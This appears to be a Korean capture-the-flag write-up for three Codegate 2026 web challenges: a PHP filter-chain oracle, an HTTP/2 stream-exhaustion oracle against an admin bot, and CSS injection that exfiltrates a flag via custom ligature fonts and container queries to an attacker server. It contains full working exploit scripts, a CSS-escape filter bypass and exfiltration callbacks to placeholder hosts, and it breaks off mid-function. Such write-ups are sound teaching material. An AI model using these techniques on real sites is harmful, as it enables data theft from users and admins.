def login(url, user, pw):
    s = requests.Session()
    s.post(f"{url}/login.php", data={"username": user, "password": pw}, allow_redirects=False)
    return s


class Oracle(Bruteforcer):
    FLIP = "convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.UCS-4|convert.base64-decode|convert.base64-encode"
    FLIP_WARNING_FRIENDLY = "convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.UCS-4|convert.base64-decode|convert.base64-encode"
    R4 = "convert.iconv.UCS-4LE.UCS-4"

    def __init__(self, sess, url, idx, redir):
        super().__init__(offset=0)
        self.sess, self.url = sess, f"{url}/hash.php"
        inner = f"http://127.0.0.1/secret.php?index={idx}&filter=string.rot13|string.rot13"
        self.res = f"{redir}?url={quote(inner, safe='')}"

    def send(self, filters):
        try:
            r = self.sess.get(self.url, params={"filter": filters, "resource": self.res}, timeout=15)
            return r.status_code >= 500
        except:
            return True


def leak_char(sess, url, idx, redir):
    o = Oracle(sess, url, idx, redir)
    t = "".join(o.find_value(p) for p in (10, 11))
    return chr(base64.b64decode("Oi" + t)[2])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--redir", default=REDIR)
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--max", type=int, default=64)
    a = ap.parse_args()
    url = a.url.rstrip("/")

    pw = sqli_admin_pw(url)
    print(f"[+] admin pw: {pw}")
    sess = login(url, "admin", pw)

    flag = []
    for i in range(a.start, a.start + a.max):
        ch = leak_char(sess, url, i, a.redir)
        flag.append(ch)
        print(f"  [{i:02d}] {ch}  {''.join(flag)}", flush=True)
        if ch == "}":
            break
    print(f"\n[+] Flag: {''.join(flag)}")


if __name__ == "__main__":
    main()
```

### Flag   
```
codegate2026{king_of_filters_can_eat_tags}  
``` 

<a id="Memo"></a>               
      
## Memo   
       
### 서비스 아키텍처  

Docker Compose로 4개의 서비스가 구성되어 있습니다.

핵심은 bot이 `external` 네트워크에만 연결되어 있어 nginx를 통해서만 앱에 접근할 수 있고, `internal` 네트워크의 web/mongo에는 직접 접근할 수 없다는 점입니다.

```yaml
services:
  nginx:        # TLS reverse proxy (port 443)
    networks: [external, internal]
  web:          # NestJS app (port 3000)
    networks: [internal]
  mongo:        # MongoDB
    networks: [internal]
  bot:          # Puppeteer admin bot (port 5000)
    networks: [external]
```

- **nginx**: HTTPS(443) + HTTP/2로 NestJS 앱에 프록시
- **web**: NestJS + Express 5, MongoDB(Mongoose), JWT 인증
- **bot**: admin으로 로그인 후 신고된 URL을 방문하는 Puppeteer 봇 (20초 대기)
- **mongo**: `users`, `memos` 컬렉션   
    
### 1. Flag Image Randomization

Dockerfile에서 빌드 시 플래그 이미지의 파일명이 랜덤화되어 저장됩니다. 

```dockerfile
# app/Dockerfile
RUN if [ -f /app/src/images/FLAG.png ]; then \
    name=$(openssl rand -hex 8) && \
    mv /app/src/images/FLAG.png /app/src/images/flag_$name.png; \
    fi
```

### 2. Image Service — Admin Endpoint의 Prefix Matching
     
`getAdminImagePath()` 함수는 정확한 파일명 매칭에 실패하면 `startsWith`로 prefix matching을 수행합니다.  
    
예를 들어, `filename=flag_a`를 요청하면 `flag_a`로 시작하는 파일이 있을 때 해당 파일을 반환합니다. 이를 통해 파일명을 한 글자씩 알아낼 수 있습니다.

```typescript
// app/src/api/image/image.service.ts
getAdminImagePath(filename: string): string | null {
    const imagePath = this.resolveSafePath(filename);

    if (imagePath && existsSync(imagePath)) return imagePath;

    // Exact match 실패 시 prefix matching fallback
    const files = readdirSync(this.getImageDir());
    const matched = files.find(file => file.startsWith(filename));

    if (!matched) return null;

    return this.resolveSafePath(matched);
}
```
    
반면, `getImagePath()` 함수는 파일 명이 정확히 매칭되는지만 확인합니다.   

```typescript
// app/src/api/image/image.service.ts
getImagePath(filename: string): string | null {
    const imagePath = this.resolveSafePath(filename);
    if (!imagePath || !existsSync(imagePath)) return null;
    return imagePath;
}
```

### 3. Image Controller — Admin Guard + sec-fetch-site 체크
    
관리자 이미지 조회 API(`/api/image/admin`)는 다음과 같이 동작합니다. 

1. `AdminGuard`: `req.user.role === 'admin'`이어야 접근 가능
2. `sec-fetch-site: same-origin` 체크: same-origin 요청만 허용
3. 파일이 없으면 `return` 만 하고 응답 미반환  

```typescript
// app/src/api/image/image.controller.ts
@Get('/admin')
@UseGuards(AdminGuard)
async getImageAdmin(
    @Query('filename') filename: string,
    @Req() req: Request,
    @Res() res: Response
): Promise<void> {
    const site = req.get('sec-fetch-site');

    if (site !== 'same-origin') throw new HttpException('Unauthorized.', 401);

    if (!filename) throw new HttpException('filename is required.', 400);

    const imagePath = this.imageService.getAdminImagePath(filename);
    if (!imagePath) return;  // ← 응답 미반환 & 연결 유지

    return res.sendFile(imagePath);
}
```
   
일반 이미지 조회 API(`/api/image/`)도 동일하게 파일이 존재하지 않을 경우, 응답을 반환하지 않습니다.   
   
즉, 관리자/일반 이미지 조회 모두 파일 명이 매칭되지 않을 경우, 응답을 반환하지 않고 연결을 유지한 상태가 됩니다.     

```typescript
@Get('/')
async getImage(@Query('filename') filename, @Res() res) {
    if (!filename) throw new HttpException('filename is required.', 400);
    const imagePath = this.imageService.getImagePath(filename);
    if (!imagePath) return;  // ← hang!
    return res.sendFile(imagePath);
}
```

### 4. Memo Content — HTML Injection via `@()` Syntax
     
메모 생성 시, 메모 내용(content)에 `@(filename)` 패턴을 쓰면 자동으로 `<img>` 태그로 변환됩니다.   

```typescript
// app/src/api/memo/memo.service.ts
async createMemo(data: CreateMemoDto, author: string): Promise<void> {
    const replacedContent = data.content.replace(/@\(([a-zA-Z0-9.]+)\)/g, (match, filename) => {
        return `<img src="/api/image?filename=${filename}">`;
    });
    // ...
}
```   

### 5. Shared Memo Page — View Increment Timing
    
`<img>` 태그는 화이트리스트에 포함되어 있어 직접 태그를 삽입할 수 있습니다. 

```javascript
// app/src/public/js/memo-shared.js
const renderMemo = (data) => {
const option = {
    ALLOWED_TAGS: [
        'b', 'strong', 'i', 'em', 'u', 's', 'del',
        'p', 'br', 'ul', 'ol', 'li', 'span', 'img'
    ],
};

const sanitizedTitle = DOMPurify.sanitize(data.title, option);
const sanitizedContent = DOMPurify.sanitize(data.content, option);

title.innerHTML = sanitizedTitle;
content.innerHTML = sanitizedContent;
};

window.addEventListener("load", async () => {
    const data = await fetchMemo();
    if (!data) return;

    renderMemo(data);          // innerHTML로 content 삽입 → img 태그 로드 시작
    await sleep(500);          // 500ms 대기
    await window.appCommon.getJson(`/api/memo/${data._id}/view`, { method: "POST" });
                               // ← view increment POST 요청
});
```   

### 6. Bot Behavior
     
봇은 admin 권한으로 로그인한 후 신고된 URL을 방문하고 20초 동안 대기합니다. admin 세션을 가지고 있으므로 `/api/image/admin` 엔드포인트에 접근 가능합니다.   

```javascript
// bot/src/index.js
async function visitUrl(url) {
    const browser = await puppeteer.launch({ /* ... */ });
    const page = await browser.newPage();

    // 1) admin으로 로그인
    await page.goto(`${TARGET}/login`, { /* ... */ });
    await page.type('input[name="username"]', ADMIN_USERNAME);
    await page.type('input[name="password"]', ADMIN_PASSWORD);
    await page.click('button[type="submit"]');
    await delay(1000);

    // 2) 신고된 URL 방문 후 20초 대기
    await page.goto(url, { /* ... */ });
    await delay(20000);  // BOT_WAIT_MS
}
```    
    
### 7. 공격 흐름

#### Oracle Mechanism

1. 메모를 생성할 때 content에 다음과 같은 HTML을 삽입합니다:
   ```html
   <img src="/api/image/admin?filename=flag_X">  <!-- 테스트할 prefix -->
   <img src="/api/image?filename=nope_0">         <!-- blocker #0 -->
   <img src="/api/image?filename=nope_1">         <!-- blocker #1 -->
   ...
   <img src="/api/image?filename=nope_126">       <!-- blocker #126 -->
   ```

2. 총 128개의 이미지 요청 (1 admin + 127 blocker)이 발생한다.

3. **Prefix가 매칭되는 경우** (`flag_X`가 실제 파일명의 prefix):
   - admin 이미지 → 파일 존재, `res.sendFile()`로 정상 응답 → stream 해제
   - 127개 blocker → 파일 없음, `return` → hang (127 streams 점유)
   - HTTP/2 stream 128개 중 127개 점유 → view POST 요청이 들어갈 여유 있음 → `views > 0`

4. **Prefix가 매칭되지 않는 경우**:
   - admin 이미지 → 파일 없음, `return` → hang (1 stream 점유)
   - 127개 blocker → 파일 없음, `return` → hang (127 streams 점유)
   - HTTP/2 stream 128개 **전부 점유** → view POST 요청이 블로킹됨 → `views == 0`

따라서, `views > 0`이면 해당 prefix가 정답, `views == 0`이면 불일치라는 oracle이 성립하게 됩니다.

#### Brute-Force Flow
     
각 라운드에서 다음과 같이 동작하며, 플래그 이미지 파일 명을 알아낼 수 있습니다. 
    
1. 16개 후보 prefix로 memo 생성
2. 각 memo를 share하여 UUID 발급
3. 16개 shared URL을 봇에게 report
4. 봇이 각 memo를 방문할 때까지 polling
5. 정확히 1개만 `views > 0`이면 해당 글자가 정답

```
Round 1: flag_ + {0,1,...,f} → 16개 memo 생성 & share & report → views > 0인 것 = 첫 번째 hex char
Round 2: flag_X + {0,1,...,f} → 두 번째 hex char
...
Round 16: flag_XXXXXXXXXXXXXXX + {0,1,...,f} → 마지막 hex char
```

### Exploit Code

```python
import random
import string
import time
import subprocess

import requests
import urllib3

urllib3.disable_warnings()

APP = "https://15.165.70.183"
BOT = "http://15.165.70.183:5000"
REPORT_ORIGIN = "https://nginx"
CHARSET = "0123456789abcdef"
BLOCKERS = 127
POLL_INTERVAL = 2.0
POLL_ROUNDS = 15
ROUND_COOLDOWN = 22.0
FLAG_PREFIX = "flag_"
FLAG_HEX_LEN = 16  # openssl rand -hex 8 = 16 hex chars
ROUND_RETRIES = 5

s = requests.Session()
s.verify = False


def rand(n=10):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def register_and_login():
    username = f"user_{rand()}"
    s.post(f"{APP}/api/auth/register", json={"username": username, "password": "qwer1234", "name": "x"})
    s.post(f"{APP}/api/auth/login", json={"username": username, "password": "qwer1234"})
    print(f"[+] logged in as {username}")


def get_memos():
    return s.get(f"{APP}/api/user").json()["data"]["memos"]


def create_shared_memo(title, content):
    s.post(f"{APP}/api/memo", json={"title": title, "content": content})
    memo = next(m for m in get_memos() if m["title"] == title)
    key = s.post(f"{APP}/api/memo/{memo['_id']}/share").json()["data"]["sharedKey"]
    return memo["_id"], key


def report(shared_key):
    url = f"{REPORT_ORIGIN}/memo/shared?key={shared_key}"
    requests.post(f"{BOT}/report", json={"url": url}, timeout=10, verify=False)


def get_views(memo_id):
    return s.get(f"{APP}/api/memo/{memo_id}").json()["data"]["views"]


def make_content(prefix):
    token = rand()
    blockers = "".join(f'<img src="/api/image?filename=nope_{token}_{i}">' for i in range(BLOCKERS))
    return f'<img src="/api/image/admin?filename={prefix}">{blockers}'


def solve_round(prefix):
    """Try each candidate char, report all to bot, poll views to find the hit."""
    for i in range(1, ROUND_RETRIES + 1):
        candidates = []
        for ch in CHARSET:
            p = prefix + ch
            title = f"{p}_{rand(8)}"
            memo_id, key = create_shared_memo(title, make_content(p))
            candidates.append((ch, memo_id, key))

        for _, _, key in candidates:
            report(key)

        for poll in range(POLL_ROUNDS):
            time.sleep(POLL_INTERVAL)
            hits = [(ch, mid) for ch, mid, _ in candidates if get_views(mid) > 0]
            print(f"  poll={poll+1} hits={''.join(h[0] for h in hits) or '-'}")
            if len(hits) == 1:
                return hits[0][0]
            if len(hits) > 1:
                break

        if i != ROUND_RETRIES:
            time.sleep(ROUND_COOLDOWN)

    raise RuntimeError(f"failed to resolve char for prefix {prefix!r}")


def fetch_flag_image(filename):
    """Download the flag image and open it."""
    r = s.get(f"{APP}/api/image", params={"filename": filename})
    if r.status_code != 200:
        print(f"[-] failed to fetch image: {r.status_code}")
        return

    with open(filename, "wb") as f:
        f.write(r.content)
    print(f"[+] saved {filename} ({len(r.content)} bytes)")

    try:
        subprocess.run(["open", filename], check=False)
    except Exception:
        pass


def main():
    register_and_login()

    prefix = FLAG_PREFIX
    start = len(prefix) - len("flag_")
    for i in range(start, FLAG_HEX_LEN):
        ch = solve_round(prefix)
        prefix += ch
        print(f"[+] recovered: {prefix} ({i+1}/{FLAG_HEX_LEN})")
        if i < FLAG_HEX_LEN - 1:
            time.sleep(ROUND_COOLDOWN)

    filename = f"{prefix}.png"
    print(f"[+] flag filename: {filename}")
    fetch_flag_image(filename)


if __name__ == "__main__":
    main()
```
    
### Flag    
```
codegate2026{HTTP2_has_many_streams!}   
```       
      
<a id="Sealed_Board"></a>         

## Sealed Board
   
게시판 서비스에서 admin bot의 브라우저에 렌더링되는 flag를 탈취하는 문제입니다.   
단, flag는 `#flag` div에 렌더링되지만, 50ms 만에 제거됩니다.   
   
### 1. 플래그 노출 조건 (`app.py`)

admin 판별은 `admin` 쿠키와 공유 토큰 비교로 이루어집니다. flag는 `is_admin`일 때만 템플릿에 전달됩니다.

```python
def is_admin(req):
    token = load_admin_token()
    if not token:
        return False
    return req.cookies.get("admin", "") == token

@app.route("/")
def index():
    flag = os.getenv("FLAG", "flag{DUMMY_FLAG}")
    admin = is_admin(request)
    user = current_user()
    return render_template(
        "index.html",
        is_admin=admin,
        flag=flag,
        posts=visible_posts(user, admin),
        max_len=MAX_POST_LEN,
        current_user=user,
    )
```

포스트 생성은 사용자당 1개, 최대 320자로 제한됩니다.

```python
MAX_POST_LEN = 320

@app.route("/post", methods=["POST"])
def add_post():
    ...
    if find_post_by_author(user):
        return jsonify({"ok": False, "message": "one_post_per_user"}), 409
    post = extract_post_text()
    if not post or len(post) > MAX_POST_LEN:
        return jsonify({"ok": False}), 400
    ...
```

모든 응답에 `Document-Policy: force-load-at-top` 헤더가 추가되어 scroll 기반 공격이 차단됩니다.

```python
@app.after_request
def add_response_headers(response):
    response.headers["Document-Policy"] = "force-load-at-top"
    return response
```

admin일 때만 `#flag` div가 렌더링됩니다.

{% raw %}
```html
<main id="page" class="page">
  ...
  <section class="feed">
    ...
    <div id="post-list" class="post-list">
      <div class="post-card">
        <p class="post-empty">No visible posts yet.</p>
      </div>
    </div>
  </section>

  {% if is_admin %}
  <div id="flag" data-protected-flag="1">{{ flag }}</div>
  {% endif %}
</main>
```
{% endraw %}

### 2. CSS Injection (DOMPurify Sanitize + `<style>` 추출 (`app.js`))
     
`<style>` 블록이 DOMPurify 처리 전에 추출되고, sanitize 없이 원본 그대로 재삽입됩니다. 이로 인해, JS 코드를 실행할 수 없지만, **임의의 CSS를 주입**할 수 있습니다.     
    
```js
const styleBlocks = extractStyleBlocks(raw);
    const withoutStyles = raw.replace(STYLE_BLOCK_RE, "");
    if (styleBlocks.some((cssText) => hasRemoteStyleReference(cssText))) {
      return false;
    }

    const clean = DOMPurify.sanitize(withoutStyles, {
      ALLOWED_TAGS: [
        "a",
        "b",
        "blockquote",
        "br",
        "code",
        "div",
        "em",
        "i",
        "li",
        "ol",
        "p",
        "pre",
        "s",
        "span",
        "strong",
        "u",
        "ul",
      ],
      ALLOWED_ATTR: ["class", "href", "rel", "target", "title"],
      FORBID_TAGS: [
        "audio",
        "canvas",
        "details",
        "embed",
        "form",
        "iframe",
        "img",
        "input",
        "math",
        "object",
        "option",
        "select",
        "source",
        "summary",
        "svg",
        "textarea",
        "track",
        "video",
      ],
      FORBID_ATTR: ["loading", "onerror", "onload", "src", "srcset", "style"],
      ALLOW_DATA_ATTR: false,
      KEEP_CONTENT: true,
    });
```    

### 3. CSS URL 필터 우회

`hasRemoteStyleReference()` 함수는 CSS 주석 제거 후 다음 패턴을 차단합니다.
- `/\b(?:https?|data)\s*:/i` — `http:`, `https:`, `data:` 프로토콜
- `//` 문자열 — protocol-relative URL

```js
const hasRemoteStyleReference = (cssText) => {
    const normalized = stripCssComments(cssText);
    return /\b(?:https?|data)\s*:/i.test(normalized) || normalized.includes("//");
};
```   
     
하지만, **CSS 이스케이프 시퀀스**를 사용하면 이를 우회할 수 있습니다.   
- `\68` → `h` (CSS escape): `\b` word boundary가 `\68` 앞에서 매칭되지 않아 regex 우회
- `\2f` → `/` (CSS escape): 리터럴 `//`가 존재하지 않아 substring 체크 우회
- CSS 파서는 이스케이프를 정상적으로 해석하므로 유효한 URL로 동작
   
```
http://evil.com  →  \68ttp:\2f/evil.com
```

#### 4. Flag 복원

아래 코드의 조건 분기를 분석하면, flag 텍스트가 복원되는 조건이 있습니다. 

`#flag` 요소의 가시성을 50ms 주기로 감시합니다. `display: none`이면 유지, `contents`면 제거, `checkVisibility()`가 true면 제거합니다.    
     
단, `display`가 `none`도 `contents`도 아니고 `checkVisibility()`가 false이면 `textContent`를 복원합니다.

| display | checkVisibility() | 결과 |
|---------|-------------------|------|
| `none` | - | 유지 (텍스트 비움 유지) |
| `contents` | - | 요소 제거 |
| 기타 | `true` | 요소 제거 |
| **기타** | **`false`** | **textContent 복원** |

```js
(function() {
    var p = document.getElementById('page');
    if (!p) return;
    var getProtectedFlag = function() {
        for (var i = 0; i < p.children.length; i += 1) {
            var node = p.children[i];
            if (
                node &&
                node.id === 'flag' &&
                node.getAttribute('data-protected-flag') === '1'
            ) {
                return node;
            }
        }
        return null;
    };
    var f = getProtectedFlag();
    if (!f) return;
    var saved = f.textContent;
    f.textContent = '';
    f.style.display = 'none';
    var check = function() {
        f = getProtectedFlag();
        if (!f || !f.parentNode) return;
        var display = getComputedStyle(f).display;
        if (display === 'none') return;
        if (display === 'contents') {
            f.remove();
            return;
        }
        if (f.checkVisibility()) {
            f.remove();
            return;
        }
        if (!f.textContent) f.textContent = saved;
    };
    setInterval(check, 50);
    new MutationObserver(check).observe(p, { childList: true, subtree: true, attributes: true });
})();
```  

게시글에 아래 CSS를 포함하게 되면, 플래그 복원 조건을 만족하게 됩니다.   
    
```css
#page { content-visibility: hidden }   /* checkVisibility() → false 유도 */
#flag { display: block !important }    /* display:none 분기 무력화 */
```
     
단, `content-visibility:hidden`은 descendant의 레이아웃까지 스킵하므로 그 상태에선 폰트 매칭과 컨테이너 쿼리도 동작하지 않습니다. 따라서, 외부 CSS에서 `@keyframes`로 reveal 시점을 분리해야 합니다. 
     
즉, `@keyframes reveal`로 1.2초 지연 후, `content-visibility:visible`로 전환합니다.     
   
50ms 내 flag 텍스트를 복원하고, reveal 시점에 비로소 폰트 로딩 / 너비 측정 / 컨테이너 쿼리 콜백이 발생하여 글자 유출이 가능합니다. reveal 이후엔 `checkVisibility()`가 `true`가 되어 guardian이 곧 요소가 제거됩니다. 
    
```css
@keyframes reveal {
  from { content-visibility: hidden }
  to   { content-visibility: visible }
}

#page {
  content-visibility: hidden;
  animation: reveal 0.001s step-end forwards !important;
  animation-delay: 1.2s !important;
}
```     

---

### 5. 공격 기법: CSS Ligature + Container Query Exfiltration
    
1. `<style>` 태그로 CSS를 주입하되, `@import`로 공격자 서버에서 전체 CSS를 로드
2. 공격자 서버에서 **Custom OpenType Ligature 폰트**를 동적으로 생성하여 제공
3. Ligature 치환으로 known prefix + candidate char 조합이 **고유한 너비의 글리프**로 치환됨
4. **CSS Grid 레이아웃**으로 `#flag`의 텍스트 너비가 컨테이너의 inline-size를 결정하게 함
5. **`@container` 쿼리**로 너비 범위를 감지하여 `background-image` URL 콜백으로 문자를 유출     
     
#### Custom Ligature 폰트 생성
     
OpenType `clig` (Contextual Ligatures) 피처를 사용합니다.      
prefix 글리프 시퀀스 뒤에 candidate 글리프가 오면, 고유한 너비를 가진 치환 글리프로 대체됩니다.   

```python
def build_font(prefix: str, alphabet: str) -> bytes:
    # 모든 기본 글리프는 advance width = 0
    for ch in chars:
        metrics[n] = (0, 0)

    # 치환 글리프는 후보별로 고유한 너비
    for i in range(len(alphabet)):
        metrics[n] = (BASE_W + STEP_W * i, 0)  # 400, 432, 464, ...

    # clig 피처: prefix + candidate → match glyph
    # sub g_0063 g_006f g_0064 g_0065 ... g_XXXX by m_XX;
    addOpenTypeFeaturesFromString(fb.font, "\n".join(lines))
```

예를 들어 prefix가 `codegate2026{`이고 다음 글자가 `b`이면:
- `c`, `o`, `d`, `e`, `g`, `a`, `t`, `e`, `2`, `0`, `2`, `6`, `{`, `b` 시퀀스가 Ligature에 매칭
- 해당 치환 글리프의 고유 너비가 `#flag` 요소의 렌더링 너비를 결정
     
#### CSS Grid + Container Query 레이아웃

```
#page (inline-grid)
├── #flag (grid-area: 1/1, width: fit-content)
│   → 텍스트 너비가 컬럼 크기를 결정
└── .feed (grid-area: 1/1, container-type: inline-size)
    └── #post-list
        → @container 쿼리로 너비 감지 → background-image 콜백
```

`#flag`와 `.feed`가 같은 그리드 셀을 차지하므로, `#flag`의 `fit-content` 너비가 `max-content` 컬럼 크기를 결정하고, `.feed`의 `container-type: inline-size`가 이 크기를 상속받습니다.

```css
#page {
  display: inline-grid !important;
  grid-template-columns: max-content !important;
}

#flag {
  grid-area: 1 / 1 !important;
  width: fit-content !important;
  font-family: "leak-..." !important;
  font-feature-settings: "liga" 1, "clig" 1 !important;
}

.feed {
  grid-area: 1 / 1 !important;
  container-name: leak !important;
  container-type: inline-size !important;
}

/* 각 후보 문자에 대한 너비 범위 감지 */
@container leak (12.8px < width) and (width < 13.8px) {
  #post-list { background-image: url("ATTACKER/h?p=...&g=b&t=...") !important; }
}
```

---

### 6. 전체 공격 흐름   
     
각 글자를 유출할 때마다 새로운 계정을 등록하고, 업데이트된 prefix로 새 포스트를 작성하여 반복합니다.     

```
[Attacker] ─── 1. Register + Post (CSS injection) ───► [Webapp]
                    │
                    │  <style>@import "\68ttp:\2f/ATTACKER/c?p=...&a=...";</style>
                    │  <style>#page{content-visibility:hidden}#flag{display:block!important}</style>
                    │
[Attacker] ─── 2. Trigger bot ──────────────────────► [AdminBot]
                    │
          [AdminBot] ─── 3. Visit /post/N ──────────► [Webapp]
                    │         (admin cookie set)
                    │
          [Webapp]  ─── 4. Render page ─────────────► [Admin Browser]
                    │         #flag div + CSS injection
                    │
    [Admin Browser] ─── 5. @import CSS ─────────────► [Attacker Server]
                    │         GET /c?p=codegate2026{&a=...
                    │
    [Admin Browser] ─── 6. Load font ──────────────► [Attacker Server]
                    │         GET /f?p=codegate2026{&a=...
                    │
    [Admin Browser] ─── 7. Container query hit ────► [Attacker Server]
                              GET /h?p=codegate2026{&a=b&t=...
                              → 다음 글자 'b' 유출!
```
   
---

### Exploit Code   
   
{% raw %}   
```python
#!/usr/bin/env python3
"""
Sealed Board CTF — CSS Ligature + Container Query Flag Exfiltration
===================================================================

Attack chain:
  1. After applying DOMPurify into raw css, it includes the <style> tag
  2. CSS escape (\68ttp:\2f/) bypasses hasRemoteStyleReference filter
     - \68ttp:  avoids /\b(?:https?|data)\s*:/i  regex match
     - \2f/     avoids literal "//" substring check
  3. @import loads external CSS from attacker server (no size limit)
  4. Inline prelude sets #page { content-visibility:hidden } + #flag { display:block!important }
     → #flag is in a "not being rendered" subtree → checkVisibility()=false (per spec default)
     → Guardian restores flag textContent (display≠none/contents, checkVisibility()=false)
  5. Custom OpenType font with clig ligatures:
     known_prefix + candidate_char → replacement glyph with unique width
  6. CSS Grid layout makes #flag's text width drive the container's inline-size
  7. @container queries detect the width → fire background-image callback → leak char

Requirements:
  pip install fonttools flask requests

Usage:
  python3 solve.py \
    --attacker http://host.docker.internal:5555 \
    --target   http://localhost:5000 \
    --bot      http://localhost:5001 \
    --port     5555             

  The script runs an HTTP server on the specified port and orchestrates the
  attack automatically, one character at a time.
"""
   
import argparse
import io
import json
import logging
import queue
import secrets
import threading
import time
import urllib.parse

import requests
from flask import Flask, Response
from flask import request as freq
from fontTools.feaLib.builder import addOpenTypeFeaturesFromString
from fontTools.fontBuilder import FontBuilder
from fontTools.pens.ttGlyphPen import TTGlyphPen

# ─── Constants ────────────────────────────────────────────────────────────────

UPM = 1000          # units per em
FONT_PX = 32        # font-size in CSS pixels
BASE_W = 400        # base glyph width (units) for candidate index 0
STEP_W = 32         # width increment per candidate index


# ─── Font Builder ─────────────────────────────────────────────────────────────

def _empty_glyph():
    return TTGlyphPen(None).glyph()


def _gname(ch):
    return f"g_{ord(ch):04x}"


def _mname(i):
    return f"m_{i:02d}"


def _w_units(i):
    return BASE_W + STEP_W * i


def _w_px(units):
    return (units / UPM) * FONT_PX


def build_font(prefix: str, alphabet: str) -> bytes:
    """
    Build a TrueType font with a clig ligature feature:
      prefix_glyphs + candidate_glyph[i] → match_glyph[i]  (unique width)
    All base character glyphs have zero advance width so only the matched
    substitution glyph contributes to the element's rendered width.
    """
    chars = list(dict.fromkeys(alphabet + prefix))
    order = [".notdef"]
    glyphs = {".notdef": _empty_glyph()}
    metrics = {".notdef": (0, 0)}
    cmap = {}

    for ch in chars:
        n = _gname(ch)
        order.append(n)
        glyphs[n] = _empty_glyph()
        metrics[n] = (0, 0)
        cmap[ord(ch)] = n

    for i in range(len(alphabet)):
        n = _mname(i)
        order.append(n)
        glyphs[n] = _empty_glyph()
        metrics[n] = (_w_units(i), 0)

    fb = FontBuilder(UPM, isTTF=True)
    fb.setupGlyphOrder(order)
    fb.setupCharacterMap(cmap)
    fb.setupGlyf(glyphs)
    fb.setupHorizontalMetrics(metrics)
    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupNameTable({
        "familyName": "Leak", "styleName": "Regular",
        "uniqueFontIdentifier": f"Leak-{len(prefix)}",
        "fullName": "Leak Regular", "psName": "Leak-Regular",
    })
    fb.setupOS2(sTypoAscender=800, sTypoDescender=-200,
                sTypoLineGap=0, usWinAscent=800, usWinDescent=200)
    fb.setupPost()
    fb.setupMaxp()

    pfx_names = " ".join(_gname(c) for c in prefix)
    lines = ["feature clig {"]
    for i, ch in enumerate(alphabet):
        lines.append(f"  sub {pfx_names} {_gname(ch)} by {_mname(i)};")
    lines.append("} clig;")
    addOpenTypeFeaturesFromString(fb.font, "\n".join(lines))

    buf = io.BytesIO()
    fb.save(buf)
    return buf.getvalue()


# ─── CSS Builder ──────────────────────────────────────────────────────────────

def build_css(prefix: str, alphabet: str, tag: str, base: str) -> str:
    ep = urllib.parse.quote(prefix, safe="")
    ea = urllib.parse.quote(alphabet, safe="")
    et = urllib.parse.quote(tag, safe="")
    font_url = f"{base}/f?p={ep}&a={ea}"

    # Container query rules — one per candidate character
    cq_rules = []
    for i, ch in enumerate(alphabet):
        cur = _w_units(i)
        lo_u = _w_units(i - 1) if i > 0 else cur - STEP_W
        hi_u = _w_units(i + 1) if i + 1 < len(alphabet) else cur + STEP_W
        lo_px = _w_px((lo_u + cur) / 2.0)
        hi_px = _w_px((cur + hi_u) / 2.0)
        eg = urllib.parse.quote(ch, safe="")
        hit_url = f"{base}/h?p={ep}&g={eg}&t={et}"
        cq_rules.append(
            f"@container leak ({lo_px:.1f}px < width) and (width < {hi_px:.1f}px) {{\n"
            f"  #post-list {{ background-image: url(\"{hit_url}\") !important; }}\n"
            f"}}"
        )

    font_id = f"leak-{ep}"

    return f"""\
@keyframes reveal {{
  from {{ content-visibility: hidden }}
  to   {{ content-visibility: visible }}
}}

body::before {{
  content: "A";
  position: fixed; top: 0; left: 0;
  color: transparent;
  font-family: "{font_id}" !important;
  font-size: {FONT_PX}px !important;
  font-feature-settings: "liga" 1, "clig" 1 !important;
  white-space: pre !important;
}}

#page {{
  display: inline-grid !important;
  grid-template-columns: max-content !important;
  width: fit-content !important;
  min-width: 0 !important;
  content-visibility: hidden;
  animation: reveal 0.001s step-end forwards !important;
  animation-delay: 1.2s !important;
}}

#page > :not(.feed):not(#flag) {{
  display: none !important;
}}

.feed {{
  display: block !important;
  grid-area: 1 / 1 !important;
  width: auto !important;
  min-width: 0 !important;
  margin: 0 !important; padding: 0 !important; border: 0 !important;
  background: transparent !important;
  box-shadow: none !important;
  container-name: leak !important;
  container-type: inline-size !important;
}}

.feed > :not(#post-list) {{
  display: none !important;
}}

#post-list {{
  display: block !important;
  width: 4px !important; height: 4px !important;
  margin: 0 !important; padding: 0 !important; border: 0 !important;
  background-repeat: no-repeat !important;
  background-size: 1px 1px !important;
}}

#flag {{
  display: block !important;
  visibility: hidden !important;
  grid-area: 1 / 1 !important;
  width: fit-content !important;
  margin: 0 !important; padding: 0 !important; border: 0 !important;
  white-space: pre !important;
  overflow: visible !important;
  font-family: "{font_id}" !important;
  font-size: {FONT_PX}px !important;
  line-height: 1 !important;
  font-kerning: none !important;
  font-feature-settings: "liga" 1, "clig" 1 !important;
}}

@font-face {{
  font-family: "{font_id}";
  src: url("{font_url}") format("truetype");
}}

{chr(10).join(cq_rules)}
"""


# ─── Attacker Flask Server ───────────────────────────────────────────────────

app = Flask(__name__)
hit_queue: queue.Queue = queue.Queue()

# Suppress Flask/Werkzeug request logs
logging.getLogger("werkzeug").setLevel(logging.ERROR)


@app.get("/c")
def serve_css():
    """Serve dynamically generated CSS payload."""
    p = freq.args.get("p", "")
    a = freq.args.get("a", "abcdefghijklmnopqrstuvwxyz0123456789_}")
    t = freq.args.get("t", "x")
    base = f"{freq.scheme}://{freq.host}"
    return Response(build_css(p, a, t, base), mimetype="text/css")


@app.get("/f")
def serve_font():
    """Serve dynamically generated ligature font."""
    p = freq.args.get("p", "")
    a = freq.args.get("a", "abcdefghijklmnopqrstuvwxyz0123456789_}")
    return Response(
        build_font(p, a), mimetype="font/ttf",
        headers={"Access-Control-Allow-Origin": "*"},
    )


@app.get("/h")
def serve_hit():
    """Receive exfiltration callback from admin browser."""
    p = freq.args.get("p", "")
    g = freq.args.get("g", "")
    t = freq.args.get("t", "")
    if g:
        hit_queue.put({"prefix": p, "guess": g, "tag": t, "ts": time.time()})
        print(f"  [HIT] prefix='{p}' next='{g}' tag='{t}'")
    return Response(b"", mimetype="image/png")


# ─── Exploit Client ──────────────────────────────────────────────────────────

def css_escape_url(url: str) -> str:
    """
